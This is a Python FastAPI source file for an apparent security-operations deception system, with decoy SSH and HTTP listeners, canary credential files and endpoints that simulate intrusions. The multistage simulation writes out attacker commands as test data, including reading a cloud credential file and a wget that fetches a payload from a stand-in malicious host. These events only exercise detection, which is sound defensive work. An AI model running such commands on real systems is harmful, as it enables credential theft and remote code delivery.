import asyncio
import json
import os
from contextlib import asynccontextmanager
from datetime import datetime, timezone, timedelta
from typing import Dict, Any

from fastapi import FastAPI, Request, Body
from fastapi.responses import HTMLResponse
from fastapi.templating import Jinja2Templates

from modules.deception_engine import deploy_decoys
from modules.pipeline import run_soc_pipeline
from storage.event_store import EventStore
from decoys.honeypot_services import DecoyListeners

with open("config/decoys.json", "r") as f:
    DECOYS_CONFIG = json.load(f)

with open("config/policy.json", "r") as f:
    POLICY_CONFIG = json.load(f)

event_store = EventStore("logs/soc_deception.db")
listeners = None


@asynccontextmanager
async def lifespan(app: FastAPI):
    global listeners
    loop = asyncio.get_running_loop()
    listeners = DecoyListeners(
        ingest_callback=lambda evt: run_soc_pipeline(evt, event_store, POLICY_CONFIG),
        loop=loop
    )
    try:
        await listeners.start_ssh_decoy("127.0.0.1", 2222)
        await listeners.start_http_decoy("127.0.0.1", 8081)
        listeners.start_canary_file_watcher("data/canary_files")
    except Exception as e:
        event_store.log_audit("system", "DECOY_LISTENER_WARN", "listeners", "degraded", {"error": str(e)})
    yield
    if listeners:
        await listeners.stop_all()


app = FastAPI(title="Autonomous SOC Deception System", version="1.0.0", lifespan=lifespan)
templates = Jinja2Templates(directory="dashboard/templates")


@app.get("/", response_class=HTMLResponse)
async def dashboard(request: Request):
    return templates.TemplateResponse("index.html", {"request": request})


@app.get("/api/decoys/status")
async def get_decoys_status():
    return deploy_decoys(DECOYS_CONFIG)


@app.post("/api/telemetry")
async def ingest_telemetry(payload: Dict[str, Any] = Body(...)):
    operator_approved = bool(payload.pop("operator_approved", False)) if isinstance(payload, dict) else False
    result = await run_soc_pipeline(payload, event_store, POLICY_CONFIG, operator_approved=operator_approved)
    return result


@app.get("/api/events")
async def list_events(limit: int = 100):
    return {"events": event_store.get_all_events(limit=limit)}


@app.get("/api/cases")
async def list_cases(limit: int = 50):
    return {"cases": event_store.get_cases(limit=limit)}


@app.get("/api/audit")
async def list_audit(limit: int = 100):
    return {"audit": event_store.get_audit_trail(limit=limit)}


@app.post("/api/policy/approve")
async def approve_pending_action(body: Dict[str, Any] = Body(...)):
    source_ip = body.get("source_ip", "192.168.56.105")
    synthetic_confirm = {
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "source_ip": source_ip,
        "protocol": "POLICY_OVERRIDE",
        "event_type": "CANARY_TRIGGER",
        "asset_id": "soc-analyst-console",
        "command": "Analyst approved containment action"
    }
    return await run_soc_pipeline(synthetic_confirm, event_store, POLICY_CONFIG, operator_approved=True)


@app.post("/api/simulate/single")
async def simulate_single():
    evt = {
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "source_ip": "10.14.22.41",
        "destination": "127.0.0.1:8081",
        "protocol": "HTTP",
        "event_type": "DECOY_HTTP_ACCESS",
        "command": "GET /admin/login.php HTTP/1.1",
        "asset_id": "decoy-http-admin-01"
    }
    return await run_soc_pipeline(evt, event_store, POLICY_CONFIG)


@app.post("/api/simulate/canary")
async def simulate_canary():
    evt = {
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "source_ip": "172.16.99.14",
        "destination": "data/canary_files/aws_prod_credentials.csv",
        "protocol": "FILE_SYSTEM",
        "event_type": "CANARY_TRIGGER",
        "username": "svc-backup-prod",
        "command": "cat /srv/backup/aws_prod_credentials.csv",
        "asset_id": "decoy-canary-creds-01"
    }
    return await run_soc_pipeline(evt, event_store, POLICY_CONFIG)


@app.post("/api/simulate/multistage")
async def simulate_multistage():
    attacker_ip = "192.168.56.105"
    base = datetime.now(timezone.utc)
    sequence = [
        {
            "timestamp": (base + timedelta(seconds=1)).isoformat(),
            "source_ip": attacker_ip,
            "destination": "127.0.0.1:8081",
            "protocol": "HTTP",
            "event_type": "DECOY_HTTP_ACCESS",
            "command": "GET /admin/.env HTTP/1.1",
            "asset_id": "decoy-http-admin-01"
        },
        {
            "timestamp": (base + timedelta(seconds=5)).isoformat(),
            "source_ip": attacker_ip,
            "destination": "127.0.0.1:2222",
            "protocol": "SSH",
            "event_type": "INVALID_CREDENTIAL_USE",
            "username": "admin",
            "asset_id": "decoy-ssh-01"
        },
        {
            "timestamp": (base + timedelta(seconds=9)).isoformat(),
            "source_ip": attacker_ip,
            "destination": "127.0.0.1:2222",
            "protocol": "SSH",
            "event_type": "DECOY_LOGIN",
            "username": "svc-backup-prod",
            "asset_id": "decoy-ssh-01"
        },
        {
            "timestamp": (base + timedelta(seconds=14)).isoformat(),
            "source_ip": attacker_ip,
            "destination": "data/canary_files/aws_prod_credentials.csv",
            "protocol": "FILE_SYSTEM",
            "event_type": "CANARY_TRIGGER",
            "username": "svc-backup-prod",
            "command": "cat aws_prod_credentials.csv",
            "asset_id": "decoy-canary-creds-01"
        },
        {
            "timestamp": (base + timedelta(seconds=19)).isoformat(),
            "source_ip": attacker_ip,
            "destination": "127.0.0.1:2222",
            "protocol": "SSH",
            "event_type": "DECOY_COMMAND",
            "username": "svc-backup-prod",
            "command": "wget http://malicious.example/payload.sh -O /tmp/p.sh",
            "asset_id": "decoy-ssh-01"
        }
    ]
    last_result = None
    for step in sequence:
        last_result = await run_soc_pipeline(step, event_store, POLICY_CONFIG)
    return last_result


if __name__ == "__main__":
    import uvicorn
    uvicorn.run("main:app", host="127.0.0.1", port=8000, reload=False)
